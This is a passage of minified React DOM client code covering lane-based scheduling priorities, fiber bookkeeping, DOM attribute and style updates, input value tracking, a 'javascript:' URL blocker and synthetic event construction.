		t !== e && (z(W, l), z(U, e));
	}
	function bu(l) {
		W.current === l && (M(U), M(W)),
			Jl.current === l && (M(Jl), (ou._currentValue = B));
	}
	var Bn = Object.prototype.hasOwnProperty,
		Yn = N.unstable_scheduleCallback,
		wn = N.unstable_cancelCallback,
		fd = N.unstable_shouldYield,
		sd = N.unstable_requestPaint,
		xt = N.unstable_now,
		rd = N.unstable_getCurrentPriorityLevel,
		uf = N.unstable_ImmediatePriority,
		nf = N.unstable_UserBlockingPriority,
		Su = N.unstable_NormalPriority,
		od = N.unstable_LowPriority,
		cf = N.unstable_IdlePriority,
		dd = N.log,
		hd = N.unstable_setDisableYieldValue,
		ba = null,
		kl = null;
	function Qt(l) {
		if (
			(typeof dd == "function" && hd(l),
			kl && typeof kl.setStrictMode == "function")
		)
			try {
				kl.setStrictMode(ba, l);
			} catch {}
	}
	var Wl = Math.clz32 ? Math.clz32 : yd,
		md = Math.log,
		vd = Math.LN2;
	function yd(l) {
		return (l >>>= 0), l === 0 ? 32 : (31 - ((md(l) / vd) | 0)) | 0;
	}
	var pu = 256,
		Tu = 4194304;
	function ve(l) {
		var t = l & 42;
		if (t !== 0) return t;
		switch (l & -l) {
			case 1:
				return 1;
			case 2:
				return 2;
			case 4:
				return 4;
			case 8:
				return 8;
			case 16:
				return 16;
			case 32:
				return 32;
			case 64:
				return 64;
			case 128:
				return 128;
			case 256:
			case 512:
			case 1024:
			case 2048:
			case 4096:
			case 8192:
			case 16384:
			case 32768:
			case 65536:
			case 131072:
			case 262144:
			case 524288:
			case 1048576:
			case 2097152:
				return l & 4194048;
			case 4194304:
			case 8388608:
			case 16777216:
			case 33554432:
				return l & 62914560;
			case 67108864:
				return 67108864;
			case 134217728:
				return 134217728;
			case 268435456:
				return 268435456;
			case 536870912:
				return 536870912;
			case 1073741824:
				return 0;
			default:
				return l;
		}
	}
	function Eu(l, t, e) {
		var a = l.pendingLanes;
		if (a === 0) return 0;
		var u = 0,
			n = l.suspendedLanes,
			c = l.pingedLanes;
		l = l.warmLanes;
		var i = a & 134217727;
		return (
			i !== 0
				? ((a = i & ~n),
				  a !== 0
						? (u = ve(a))
						: ((c &= i),
						  c !== 0
								? (u = ve(c))
								: e || ((e = i & ~l), e !== 0 && (u = ve(e)))))
				: ((i = a & ~n),
				  i !== 0
						? (u = ve(i))
						: c !== 0
						? (u = ve(c))
						: e || ((e = a & ~l), e !== 0 && (u = ve(e)))),
			u === 0
				? 0
				: t !== 0 &&
				  t !== u &&
				  (t & n) === 0 &&
				  ((n = u & -u),
				  (e = t & -t),
				  n >= e || (n === 32 && (e & 4194048) !== 0))
				? t
				: u
		);
	}
	function Sa(l, t) {
		return (
			(l.pendingLanes & ~(l.suspendedLanes & ~l.pingedLanes) & t) === 0
		);
	}
	function gd(l, t) {
		switch (l) {
			case 1:
			case 2:
			case 4:
			case 8:
			case 64:
				return t + 250;
			case 16:
			case 32:
			case 128:
			case 256:
			case 512:
			case 1024:
			case 2048:
			case 4096:
			case 8192:
			case 16384:
			case 32768:
			case 65536:
			case 131072:
			case 262144:
			case 524288:
			case 1048576:
			case 2097152:
				return t + 5e3;
			case 4194304:
			case 8388608:
			case 16777216:
			case 33554432:
				return -1;
			case 67108864:
			case 134217728:
			case 268435456:
			case 536870912:
			case 1073741824:
				return -1;
			default:
				return -1;
		}
	}
	function ff() {
		var l = pu;
		return (pu <<= 1), (pu & 4194048) === 0 && (pu = 256), l;
	}
	function sf() {
		var l = Tu;
		return (Tu <<= 1), (Tu & 62914560) === 0 && (Tu = 4194304), l;
	}
	function Gn(l) {
		for (var t = [], e = 0; 31 > e; e++) t.push(l);
		return t;
	}
	function pa(l, t) {
		(l.pendingLanes |= t),
			t !== 268435456 &&
				((l.suspendedLanes = 0),
				(l.pingedLanes = 0),
				(l.warmLanes = 0));
	}
	function xd(l, t, e, a, u, n) {
		var c = l.pendingLanes;
		(l.pendingLanes = e),
			(l.suspendedLanes = 0),
			(l.pingedLanes = 0),
			(l.warmLanes = 0),
			(l.expiredLanes &= e),
			(l.entangledLanes &= e),
			(l.errorRecoveryDisabledLanes &= e),
			(l.shellSuspendCounter = 0);
		var i = l.entanglements,
			f = l.expirationTimes,
			v = l.hiddenUpdates;
		for (e = c & ~e; 0 < e; ) {
			var x = 31 - Wl(e),
				p = 1 << x;
			(i[x] = 0), (f[x] = -1);
			var y = v[x];
			if (y !== null)
				for (v[x] = null, x = 0; x < y.length; x++) {
					var g = y[x];
					g !== null && (g.lane &= -536870913);
				}
			e &= ~p;
		}
		a !== 0 && rf(l, a, 0),
			n !== 0 &&
				u === 0 &&
				l.tag !== 0 &&
				(l.suspendedLanes |= n & ~(c & ~t));
	}
	function rf(l, t, e) {
		(l.pendingLanes |= t), (l.suspendedLanes &= ~t);
		var a = 31 - Wl(t);
		(l.entangledLanes |= t),
			(l.entanglements[a] =
				l.entanglements[a] | 1073741824 | (e & 4194090));
	}
	function of(l, t) {
		var e = (l.entangledLanes |= t);
		for (l = l.entanglements; e; ) {
			var a = 31 - Wl(e),
				u = 1 << a;
			(u & t) | (l[a] & t) && (l[a] |= t), (e &= ~u);
		}
	}
	function Xn(l) {
		switch (l) {
			case 2:
				l = 1;
				break;
			case 8:
				l = 4;
				break;
			case 32:
				l = 16;
				break;
			case 256:
			case 512:
			case 1024:
			case 2048:
			case 4096:
			case 8192:
			case 16384:
			case 32768:
			case 65536:
			case 131072:
			case 262144:
			case 524288:
			case 1048576:
			case 2097152:
			case 4194304:
			case 8388608:
			case 16777216:
			case 33554432:
				l = 128;
				break;
			case 268435456:
				l = 134217728;
				break;
			default:
				l = 0;
		}
		return l;
	}
	function Qn(l) {
		return (
			(l &= -l),
			2 < l ? (8 < l ? ((l & 134217727) !== 0 ? 32 : 268435456) : 8) : 2
		);
	}
	function df() {
		var l = A.p;
		return l !== 0
			? l
			: ((l = window.event), l === void 0 ? 32 : Ko(l.type));
	}
	function bd(l, t) {
		var e = A.p;
		try {
			return (A.p = l), t();
		} finally {
			A.p = e;
		}
	}
	var Lt = Math.random().toString(36).slice(2),
		Hl = "__reactFiber$" + Lt,
		Yl = "__reactProps$" + Lt,
		He = "__reactContainer$" + Lt,
		Ln = "__reactEvents$" + Lt,
		Sd = "__reactListeners$" + Lt,
		pd = "__reactHandles$" + Lt,
		hf = "__reactResources$" + Lt,
		Ta = "__reactMarker$" + Lt;
	function Zn(l) {
		delete l[Hl], delete l[Yl], delete l[Ln], delete l[Sd], delete l[pd];
	}
	function Ce(l) {
		var t = l[Hl];
		if (t) return t;
		for (var e = l.parentNode; e; ) {
			if ((t = e[He] || e[Hl])) {
				if (
					((e = t.alternate),
					t.child !== null || (e !== null && e.child !== null))
				)
					for (l = Do(l); l !== null; ) {
						if ((e = l[Hl])) return e;
						l = Do(l);
					}
				return t;
			}
			(l = e), (e = l.parentNode);
		}
		return null;
	}
	function qe(l) {
		if ((l = l[Hl] || l[He])) {
			var t = l.tag;
			if (
				t === 5 ||
				t === 6 ||
				t === 13 ||
				t === 26 ||
				t === 27 ||
				t === 3
			)
				return l;
		}
		return null;
	}
	function Ea(l) {
		var t = l.tag;
		if (t === 5 || t === 26 || t === 27 || t === 6) return l.stateNode;
		throw Error(h(33));
	}
	function Be(l) {
		var t = l[hf];
		return (
			t ||
				(t = l[hf] =
					{
						hoistableStyles: new Map(),
						hoistableScripts: new Map(),
					}),
			t
		);
	}
	function Tl(l) {
		l[Ta] = !0;
	}
	var mf = new Set(),
		vf = {};
	function ye(l, t) {
		Ye(l, t), Ye(l + "Capture", t);
	}
	function Ye(l, t) {
		for (vf[l] = t, l = 0; l < t.length; l++) mf.add(t[l]);
	}
	var Td = RegExp(
			"^[:A-Z_a-z\\u00C0-\\u00D6\\u00D8-\\u00F6\\u00F8-\\u02FF\\u0370-\\u037D\\u037F-\\u1FFF\\u200C-\\u200D\\u2070-\\u218F\\u2C00-\\u2FEF\\u3001-\\uD7FF\\uF900-\\uFDCF\\uFDF0-\\uFFFD][:A-Z_a-z\\u00C0-\\u00D6\\u00D8-\\u00F6\\u00F8-\\u02FF\\u0370-\\u037D\\u037F-\\u1FFF\\u200C-\\u200D\\u2070-\\u218F\\u2C00-\\u2FEF\\u3001-\\uD7FF\\uF900-\\uFDCF\\uFDF0-\\uFFFD\\-.0-9\\u00B7\\u0300-\\u036F\\u203F-\\u2040]*$"
		),
		yf = {},
		gf = {};
	function Ed(l) {
		return Bn.call(gf, l)
			? !0
			: Bn.call(yf, l)
			? !1
			: Td.test(l)
			? (gf[l] = !0)
			: ((yf[l] = !0), !1);
	}
	function Nu(l, t, e) {
		if (Ed(t))
			if (e === null) l.removeAttribute(t);
			else {
				switch (typeof e) {
					case "undefined":
					case "function":
					case "symbol":
						l.removeAttribute(t);
						return;
					case "boolean":
						var a = t.toLowerCase().slice(0, 5);
						if (a !== "data-" && a !== "aria-") {
							l.removeAttribute(t);
							return;
						}
				}
				l.setAttribute(t, "" + e);
			}
	}
	function ju(l, t, e) {
		if (e === null) l.removeAttribute(t);
		else {
			switch (typeof e) {
				case "undefined":
				case "function":
				case "symbol":
				case "boolean":
					l.removeAttribute(t);
					return;
			}
			l.setAttribute(t, "" + e);
		}
	}
	function zt(l, t, e, a) {
		if (a === null) l.removeAttribute(e);
		else {
			switch (typeof a) {
				case "undefined":
				case "function":
				case "symbol":
				case "boolean":
					l.removeAttribute(e);
					return;
			}
			l.setAttributeNS(t, e, "" + a);
		}
	}
	var Vn, xf;
	function we(l) {
		if (Vn === void 0)
			try {
				throw Error();
			} catch (e) {
				var t = e.stack.trim().match(/\n( *(at )?)/);
				(Vn = (t && t[1]) || ""),
					(xf =
						-1 <
						e.stack.indexOf(`
    at`)
							? " (<anonymous>)"
							: -1 < e.stack.indexOf("@")
							? "@unknown:0:0"
							: "");
			}
		return (
			`
` +
			Vn +
			l +
			xf
		);
	}
	var Kn = !1;
	function Jn(l, t) {
		if (!l || Kn) return "";
		Kn = !0;
		var e = Error.prepareStackTrace;
		Error.prepareStackTrace = void 0;
		try {
			var a = {
				DetermineComponentFrameRoot: function () {
					try {
						if (t) {
							var p = function () {
								throw Error();
							};
							if (
								(Object.defineProperty(p.prototype, "props", {
									set: function () {
										throw Error();
									},
								}),
								typeof Reflect == "object" && Reflect.construct)
							) {
								try {
									Reflect.construct(p, []);
								} catch (g) {
									var y = g;
								}
								Reflect.construct(l, [], p);
							} else {
								try {
									p.call();
								} catch (g) {
									y = g;
								}
								l.call(p.prototype);
							}
						} else {
							try {
								throw Error();
							} catch (g) {
								y = g;
							}
							(p = l()) &&
								typeof p.catch == "function" &&
								p.catch(function () {});
						}
					} catch (g) {
						if (g && y && typeof g.stack == "string")
							return [g.stack, y.stack];
					}
					return [null, null];
				},
			};
			a.DetermineComponentFrameRoot.displayName =
				"DetermineComponentFrameRoot";
			var u = Object.getOwnPropertyDescriptor(
				a.DetermineComponentFrameRoot,
				"name"
			);
			u &&
				u.configurable &&
				Object.defineProperty(a.DetermineComponentFrameRoot, "name", {
					value: "DetermineComponentFrameRoot",
				});
			var n = a.DetermineComponentFrameRoot(),
				c = n[0],
				i = n[1];
			if (c && i) {
				var f = c.split(`
`),
					v = i.split(`
`);
				for (
					u = a = 0;
					a < f.length &&
					!f[a].includes("DetermineComponentFrameRoot");

				)
					a++;
				for (
					;
					u < v.length &&
					!v[u].includes("DetermineComponentFrameRoot");

				)
					u++;
				if (a === f.length || u === v.length)
					for (
						a = f.length - 1, u = v.length - 1;
						1 <= a && 0 <= u && f[a] !== v[u];

					)
						u--;
				for (; 1 <= a && 0 <= u; a--, u--)
					if (f[a] !== v[u]) {
						if (a !== 1 || u !== 1)
							do
								if ((a--, u--, 0 > u || f[a] !== v[u])) {
									var x =
										`
` + f[a].replace(" at new ", " at ");
									return (
										l.displayName &&
											x.includes("<anonymous>") &&
											(x = x.replace(
												"<anonymous>",
												l.displayName
											)),
										x
									);
								}
							while (1 <= a && 0 <= u);
						break;
					}
			}
		} finally {
			(Kn = !1), (Error.prepareStackTrace = e);
		}
		return (e = l ? l.displayName || l.name : "") ? we(e) : "";
	}
	function Nd(l) {
		switch (l.tag) {
			case 26:
			case 27:
			case 5:
				return we(l.type);
			case 16:
				return we("Lazy");
			case 13:
				return we("Suspense");
			case 19:
				return we("SuspenseList");
			case 0:
			case 15:
				return Jn(l.type, !1);
			case 11:
				return Jn(l.type.render, !1);
			case 1:
				return Jn(l.type, !0);
			case 31:
				return we("Activity");
			default:
				return "";
		}
	}
	function bf(l) {
		try {
			var t = "";
			do (t += Nd(l)), (l = l.return);
			while (l);
			return t;
		} catch (e) {
			return (
				`
Error generating stack: ` +
				e.message +
				`
` +
				e.stack
			);
		}
	}
	function ut(l) {
		switch (typeof l) {
			case "bigint":
			case "boolean":
			case "number":
			case "string":
			case "undefined":
				return l;
			case "object":
				return l;
			default:
				return "";
		}
	}
	function Sf(l) {
		var t = l.type;
		return (
			(l = l.nodeName) &&
			l.toLowerCase() === "input" &&
			(t === "checkbox" || t === "radio")
		);
	}
	function jd(l) {
		var t = Sf(l) ? "checked" : "value",
			e = Object.getOwnPropertyDescriptor(l.constructor.prototype, t),
			a = "" + l[t];
		if (
			!l.hasOwnProperty(t) &&
			typeof e < "u" &&
			typeof e.get == "function" &&
			typeof e.set == "function"
		) {
			var u = e.get,
				n = e.set;
			return (
				Object.defineProperty(l, t, {
					configurable: !0,
					get: function () {
						return u.call(this);
					},
					set: function (c) {
						(a = "" + c), n.call(this, c);
					},
				}),
				Object.defineProperty(l, t, { enumerable: e.enumerable }),
				{
					getValue: function () {
						return a;
					},
					setValue: function (c) {
						a = "" + c;
					},
					stopTracking: function () {
						(l._valueTracker = null), delete l[t];
					},
				}
			);
		}
	}
	function zu(l) {
		l._valueTracker || (l._valueTracker = jd(l));
	}
	function pf(l) {
		if (!l) return !1;
		var t = l._valueTracker;
		if (!t) return !0;
		var e = t.getValue(),
			a = "";
		return (
			l && (a = Sf(l) ? (l.checked ? "true" : "false") : l.value),
			(l = a),
			l !== e ? (t.setValue(l), !0) : !1
		);
	}
	function Au(l) {
		if (
			((l = l || (typeof document < "u" ? document : void 0)),
			typeof l > "u")
		)
			return null;
		try {
			return l.activeElement || l.body;
		} catch {
			return l.body;
		}
	}
	var zd = /[\n"\\]/g;
	function nt(l) {
		return l.replace(zd, function (t) {
			return "\\" + t.charCodeAt(0).toString(16) + " ";
		});
	}
	function kn(l, t, e, a, u, n, c, i) {
		(l.name = ""),
			c != null &&
			typeof c != "function" &&
			typeof c != "symbol" &&
			typeof c != "boolean"
				? (l.type = c)
				: l.removeAttribute("type"),
			t != null
				? c === "number"
					? ((t === 0 && l.value === "") || l.value != t) &&
					  (l.value = "" + ut(t))
					: l.value !== "" + ut(t) && (l.value = "" + ut(t))
				: (c !== "submit" && c !== "reset") ||
				  l.removeAttribute("value"),
			t != null
				? Wn(l, c, ut(t))
				: e != null
				? Wn(l, c, ut(e))
				: a != null && l.removeAttribute("value"),
			u == null && n != null && (l.defaultChecked = !!n),
			u != null &&
				(l.checked =
					u && typeof u != "function" && typeof u != "symbol"),
			i != null &&
			typeof i != "function" &&
			typeof i != "symbol" &&
			typeof i != "boolean"
				? (l.name = "" + ut(i))
				: l.removeAttribute("name");
	}
	function Tf(l, t, e, a, u, n, c, i) {
		if (
			(n != null &&
				typeof n != "function" &&
				typeof n != "symbol" &&
				typeof n != "boolean" &&
				(l.type = n),
			t != null || e != null)
		) {
			if (!((n !== "submit" && n !== "reset") || t != null)) return;
			(e = e != null ? "" + ut(e) : ""),
				(t = t != null ? "" + ut(t) : e),
				i || t === l.value || (l.value = t),
				(l.defaultValue = t);
		}
		(a = a ?? u),
			(a = typeof a != "function" && typeof a != "symbol" && !!a),
			(l.checked = i ? l.checked : !!a),
			(l.defaultChecked = !!a),
			c != null &&
				typeof c != "function" &&
				typeof c != "symbol" &&
				typeof c != "boolean" &&
				(l.name = c);
	}
	function Wn(l, t, e) {
		(t === "number" && Au(l.ownerDocument) === l) ||
			l.defaultValue === "" + e ||
			(l.defaultValue = "" + e);
	}
	function Ge(l, t, e, a) {
		if (((l = l.options), t)) {
			t = {};
			for (var u = 0; u < e.length; u++) t["$" + e[u]] = !0;
			for (e = 0; e < l.length; e++)
				(u = t.hasOwnProperty("$" + l[e].value)),
					l[e].selected !== u && (l[e].selected = u),
					u && a && (l[e].defaultSelected = !0);
		} else {
			for (e = "" + ut(e), t = null, u = 0; u < l.length; u++) {
				if (l[u].value === e) {
					(l[u].selected = !0), a && (l[u].defaultSelected = !0);
					return;
				}
				t !== null || l[u].disabled || (t = l[u]);
			}
			t !== null && (t.selected = !0);
		}
	}
	function Ef(l, t, e) {
		if (
			t != null &&
			((t = "" + ut(t)), t !== l.value && (l.value = t), e == null)
		) {
			l.defaultValue !== t && (l.defaultValue = t);
			return;
		}
		l.defaultValue = e != null ? "" + ut(e) : "";
	}
	function Nf(l, t, e, a) {
		if (t == null) {
			if (a != null) {
				if (e != null) throw Error(h(92));
				if (Ul(a)) {
					if (1 < a.length) throw Error(h(93));
					a = a[0];
				}
				e = a;
			}
			e == null && (e = ""), (t = e);
		}
		(e = ut(t)),
			(l.defaultValue = e),
			(a = l.textContent),
			a === e && a !== "" && a !== null && (l.value = a);
	}
	function Xe(l, t) {
		if (t) {
			var e = l.firstChild;
			if (e && e === l.lastChild && e.nodeType === 3) {
				e.nodeValue = t;
				return;
			}
		}
		l.textContent = t;
	}
	var Ad = new Set(
		"animationIterationCount aspectRatio borderImageOutset borderImageSlice borderImageWidth boxFlex boxFlexGroup boxOrdinalGroup columnCount columns flex flexGrow flexPositive flexShrink flexNegative flexOrder gridArea gridRow gridRowEnd gridRowSpan gridRowStart gridColumn gridColumnEnd gridColumnSpan gridColumnStart fontWeight lineClamp lineHeight opacity order orphans scale tabSize widows zIndex zoom fillOpacity floodOpacity stopOpacity strokeDasharray strokeDashoffset strokeMiterlimit strokeOpacity strokeWidth MozAnimationIterationCount MozBoxFlex MozBoxFlexGroup MozLineClamp msAnimationIterationCount msFlex msZoom msFlexGrow msFlexNegative msFlexOrder msFlexPositive msFlexShrink msGridColumn msGridColumnSpan msGridRow msGridRowSpan WebkitAnimationIterationCount WebkitBoxFlex WebKitBoxFlexGroup WebkitBoxOrdinalGroup WebkitColumnCount WebkitColumns WebkitFlex WebkitFlexGrow WebkitFlexPositive WebkitFlexShrink WebkitLineClamp".split(
			" "
		)
	);
	function jf(l, t, e) {
		var a = t.indexOf("--") === 0;
		e == null || typeof e == "boolean" || e === ""
			? a
				? l.setProperty(t, "")
				: t === "float"
				? (l.cssFloat = "")
				: (l[t] = "")
			: a
			? l.setProperty(t, e)
			: typeof e != "number" || e === 0 || Ad.has(t)
			? t === "float"
				? (l.cssFloat = e)
				: (l[t] = ("" + e).trim())
			: (l[t] = e + "px");
	}
	function zf(l, t, e) {
		if (t != null && typeof t != "object") throw Error(h(62));
		if (((l = l.style), e != null)) {
			for (var a in e)
				!e.hasOwnProperty(a) ||
					(t != null && t.hasOwnProperty(a)) ||
					(a.indexOf("--") === 0
						? l.setProperty(a, "")
						: a === "float"
						? (l.cssFloat = "")
						: (l[a] = ""));
			for (var u in t)
				(a = t[u]), t.hasOwnProperty(u) && e[u] !== a && jf(l, u, a);
		} else for (var n in t) t.hasOwnProperty(n) && jf(l, n, t[n]);
	}
	function $n(l) {
		if (l.indexOf("-") === -1) return !1;
		switch (l) {
			case "annotation-xml":
			case "color-profile":
			case "font-face":
			case "font-face-src":
			case "font-face-uri":
			case "font-face-format":
			case "font-face-name":
			case "missing-glyph":
				return !1;
			default:
				return !0;
		}
	}
	var Md = new Map([
			["acceptCharset", "accept-charset"],
			["htmlFor", "for"],
			["httpEquiv", "http-equiv"],
			["crossOrigin", "crossorigin"],
			["accentHeight", "accent-height"],
			["alignmentBaseline", "alignment-baseline"],
			["arabicForm", "arabic-form"],
			["baselineShift", "baseline-shift"],
			["capHeight", "cap-height"],
			["clipPath", "clip-path"],
			["clipRule", "clip-rule"],
			["colorInterpolation", "color-interpolation"],
			["colorInterpolationFilters", "color-interpolation-filters"],
			["colorProfile", "color-profile"],
			["colorRendering", "color-rendering"],
			["dominantBaseline", "dominant-baseline"],
			["enableBackground", "enable-background"],
			["fillOpacity", "fill-opacity"],
			["fillRule", "fill-rule"],
			["floodColor", "flood-color"],
			["floodOpacity", "flood-opacity"],
			["fontFamily", "font-family"],
			["fontSize", "font-size"],
			["fontSizeAdjust", "font-size-adjust"],
			["fontStretch", "font-stretch"],
			["fontStyle", "font-style"],
			["fontVariant", "font-variant"],
			["fontWeight", "font-weight"],
			["glyphName", "glyph-name"],
			["glyphOrientationHorizontal", "glyph-orientation-horizontal"],
			["glyphOrientationVertical", "glyph-orientation-vertical"],
			["horizAdvX", "horiz-adv-x"],
			["horizOriginX", "horiz-origin-x"],
			["imageRendering", "image-rendering"],
			["letterSpacing", "letter-spacing"],
			["lightingColor", "lighting-color"],
			["markerEnd", "marker-end"],
			["markerMid", "marker-mid"],
			["markerStart", "marker-start"],
			["overlinePosition", "overline-position"],
			["overlineThickness", "overline-thickness"],
			["paintOrder", "paint-order"],
			["panose-1", "panose-1"],
			["pointerEvents", "pointer-events"],
			["renderingIntent", "rendering-intent"],
			["shapeRendering", "shape-rendering"],
			["stopColor", "stop-color"],
			["stopOpacity", "stop-opacity"],
			["strikethroughPosition", "strikethrough-position"],
			["strikethroughThickness", "strikethrough-thickness"],
			["strokeDasharray", "stroke-dasharray"],
			["strokeDashoffset", "stroke-dashoffset"],
			["strokeLinecap", "stroke-linecap"],
			["strokeLinejoin", "stroke-linejoin"],
			["strokeMiterlimit", "stroke-miterlimit"],
			["strokeOpacity", "stroke-opacity"],
			["strokeWidth", "stroke-width"],
			["textAnchor", "text-anchor"],
			["textDecoration", "text-decoration"],
			["textRendering", "text-rendering"],
			["transformOrigin", "transform-origin"],
			["underlinePosition", "underline-position"],
			["underlineThickness", "underline-thickness"],
			["unicodeBidi", "unicode-bidi"],
			["unicodeRange", "unicode-range"],
			["unitsPerEm", "units-per-em"],
			["vAlphabetic", "v-alphabetic"],
			["vHanging", "v-hanging"],
			["vIdeographic", "v-ideographic"],
			["vMathematical", "v-mathematical"],
			["vectorEffect", "vector-effect"],
			["vertAdvY", "vert-adv-y"],
			["vertOriginX", "vert-origin-x"],
			["vertOriginY", "vert-origin-y"],
			["wordSpacing", "word-spacing"],
			["writingMode", "writing-mode"],
			["xmlnsXlink", "xmlns:xlink"],
			["xHeight", "x-height"],
		]),
		Od =
			/^[\u0000-\u001F ]*j[\r\n\t]*a[\r\n\t]*v[\r\n\t]*a[\r\n\t]*s[\r\n\t]*c[\r\n\t]*r[\r\n\t]*i[\r\n\t]*p[\r\n\t]*t[\r\n\t]*:/i;
	function Mu(l) {
		return Od.test("" + l)
			? "javascript:throw new Error('React has blocked a javascript: URL as a security precaution.')"
			: l;
	}
	var Fn = null;
	function In(l) {
		return (
			(l = l.target || l.srcElement || window),
			l.correspondingUseElement && (l = l.correspondingUseElement),
			l.nodeType === 3 ? l.parentNode : l
		);
	}
	var Qe = null,
		Le = null;
	function Af(l) {
		var t = qe(l);
		if (t && (l = t.stateNode)) {
			var e = l[Yl] || null;
			l: switch (((l = t.stateNode), t.type)) {
				case "input":
					if (
						(kn(
							l,
							e.value,
							e.defaultValue,
							e.defaultValue,
							e.checked,
							e.defaultChecked,
							e.type,
							e.name
						),
						(t = e.name),
						e.type === "radio" && t != null)
					) {
						for (e = l; e.parentNode; ) e = e.parentNode;
						for (
							e = e.querySelectorAll(
								'input[name="' + nt("" + t) + '"][type="radio"]'
							),
								t = 0;
							t < e.length;
							t++
						) {
							var a = e[t];
							if (a !== l && a.form === l.form) {
								var u = a[Yl] || null;
								if (!u) throw Error(h(90));
								kn(
									a,
									u.value,
									u.defaultValue,
									u.defaultValue,
									u.checked,
									u.defaultChecked,
									u.type,
									u.name
								);
							}
						}
						for (t = 0; t < e.length; t++)
							(a = e[t]), a.form === l.form && pf(a);
					}
					break l;
				case "textarea":
					Ef(l, e.value, e.defaultValue);
					break l;
				case "select":
					(t = e.value), t != null && Ge(l, !!e.multiple, t, !1);
			}
		}
	}
	var Pn = !1;
	function Mf(l, t, e) {
		if (Pn) return l(t, e);
		Pn = !0;
		try {
			var a = l(t);
			return a;
		} finally {
			if (
				((Pn = !1),
				(Qe !== null || Le !== null) &&
					(mn(),
					Qe && ((t = Qe), (l = Le), (Le = Qe = null), Af(t), l)))
			)
				for (t = 0; t < l.length; t++) Af(l[t]);
		}
	}
	function Na(l, t) {
		var e = l.stateNode;
		if (e === null) return null;
		var a = e[Yl] || null;
		if (a === null) return null;
		e = a[t];
		l: switch (t) {
			case "onClick":
			case "onClickCapture":
			case "onDoubleClick":
			case "onDoubleClickCapture":
			case "onMouseDown":
			case "onMouseDownCapture":
			case "onMouseMove":
			case "onMouseMoveCapture":
			case "onMouseUp":
			case "onMouseUpCapture":
			case "onMouseEnter":
				(a = !a.disabled) ||
					((l = l.type),
					(a = !(
						l === "button" ||
						l === "input" ||
						l === "select" ||
						l === "textarea"
					))),
					(l = !a);
				break l;
			default:
				l = !1;
		}
		if (l) return null;
		if (e && typeof e != "function") throw Error(h(231, t, typeof e));
		return e;
	}
	var At = !(
			typeof window > "u" ||
			typeof window.document > "u" ||
			typeof window.document.createElement > "u"
		),
		lc = !1;
	if (At)
		try {
			var ja = {};
			Object.defineProperty(ja, "passive", {
				get: function () {
					lc = !0;
				},
			}),
				window.addEventListener("test", ja, ja),
				window.removeEventListener("test", ja, ja);
		} catch {
			lc = !1;
		}
	var Zt = null,
		tc = null,
		Ou = null;
	function Of() {
		if (Ou) return Ou;
		var l,
			t = tc,
			e = t.length,
			a,
			u = "value" in Zt ? Zt.value : Zt.textContent,
			n = u.length;
		for (l = 0; l < e && t[l] === u[l]; l++);
		var c = e - l;
		for (a = 1; a <= c && t[e - a] === u[n - a]; a++);
		return (Ou = u.slice(l, 1 < a ? 1 - a : void 0));
	}
	function _u(l) {
		var t = l.keyCode;
		return (
			"charCode" in l
				? ((l = l.charCode), l === 0 && t === 13 && (l = 13))
				: (l = t),
			l === 10 && (l = 13),
			32 <= l || l === 13 ? l : 0
		);
	}
	function Du() {
		return !0;
	}
	function _f() {
		return !1;
	}
	function wl(l) {
		function t(e, a, u, n, c) {
			(this._reactName = e),
				(this._targetInst = u),
				(this.type = a),
				(this.nativeEvent = n),
				(this.target = c),
				(this.currentTarget = null);
			for (var i in l)
				l.hasOwnProperty(i) &&
					((e = l[i]), (this[i] = e ? e(n) : n[i]));
			return (
				(this.isDefaultPrevented = (
					n.defaultPrevented != null
						? n.defaultPrevented
						: n.returnValue === !1
				)
					? Du
					: _f),
				(this.isPropagationStopped = _f),
				this
			);
		}
		return (
			R(t.prototype, {
				preventDefault: function () {
					this.defaultPrevented = !0;
					var e = this.nativeEvent;
					e &&
						(e.preventDefault
							? e.preventDefault()
							: typeof e.returnValue != "unknown" &&
							  (e.returnValue = !1),
						(this.isDefaultPrevented = Du));
				},
				stopPropagation: function () {
					var e = this.nativeEvent;
					e &&
						(e.stopPropagation
							? e.stopPropagation()
							: typeof e.cancelBubble != "unknown" &&
							  (e.cancelBubble = !0),
						(this.isPropagationStopped = Du));
				},
				persist: function () {},
				isPersistent: Du,
			}),
			t
		);
	}
	var ge = {
			eventPhase: 0,
			bubbles: 0,
			cancelable: 0,
			timeStamp: function (l) {
				return l.timeStamp || Date.now();
			},
			defaultPrevented: 0,
			isTrusted: 0,
		},
		Ru = wl(ge),
		za = R({}, ge, { view: 0, detail: 0 }),
		_d = wl(za),
		ec,
		ac,
		Aa,
		Uu = R({}, za, {
			screenX: 0,
			screenY: 0,
			clientX: 0,
			clientY: 0,
			pageX: 0,
			pageY: 0,
			ctrlKey: 0,
			shiftKey: 0,
			altKey: 0,
			metaKey: 0,
			getModifierState: nc,
			button: 0,
			buttons: 0,
			relatedTarget: function (l) {
				return l.relatedTarget === void 0
					? l.fromElement === l.srcElement
						? l.toElement
						: l.fromElement
					: l.relatedTarget;
			},
			movementX: function (l) {
				return "movementX" in l
					? l.movementX
					: (l !== Aa &&
							(Aa && l.type === "mousemove"
								? ((ec = l.screenX - Aa.screenX),
								  (ac = l.screenY - Aa.screenY))
								: (ac = ec = 0),
							(Aa = l)),
					  ec);
			},
			movementY: function (l) {
				return "movementY" in l ? l.movementY : ac;
			},
		}),
		Df = wl(Uu),
		Dd = R({}, Uu, { dataTransfer: 0 }),
		Rd = wl(Dd),
		Ud = R({}, za, { relatedTarget: 0 }),
		uc = wl(Ud),
		Hd = R({}, ge, { animationName: 0, elapsedTime: 0, pseudoElement: 0 }),
		Cd = wl(Hd),
		qd = R({}, ge, {
			clipboardData: function (l) {
				return "clipboardData" in l
					? l.clipboardData
					: window.clipboardData;
			},
		}),
		Bd = wl(qd),
		Yd = R({}, ge, { data: 0 }),
		Rf = wl(Yd),
		wd = {
			Esc: "Escape",
			Spacebar: " ",
			Left: "ArrowLeft",
			Up: "ArrowUp",
			Right: "ArrowRight",
			Down: "ArrowDown",
			Del: "Delete",
			Win: "OS",
			Menu: "ContextMenu",
			Apps: "ContextMenu",
			Scroll: "ScrollLock",
			MozPrintableKey: "Unidentified",
		},
		Gd = {
			8: "Backspace",
			9: "Tab",
			12: "Clear",
			13: "Enter",
			16: "Shift",
			17: "Control",
			18: "Alt",
			19: "Pause",
			20: "CapsLock",
			27: "Escape",
			32: " ",
			33: "PageUp",
			34: "PageDown",
			35: "End",
			36: "Home",
			37: "ArrowLeft",
			38: "ArrowUp",
			39: "ArrowRight",
			40: "ArrowDown",
			45: "Insert",
			46: "Delete",
			112: "F1",
			113: "F2",
			114: "F3",
			115: "F4",
			116: "F5",
			117: "F6",
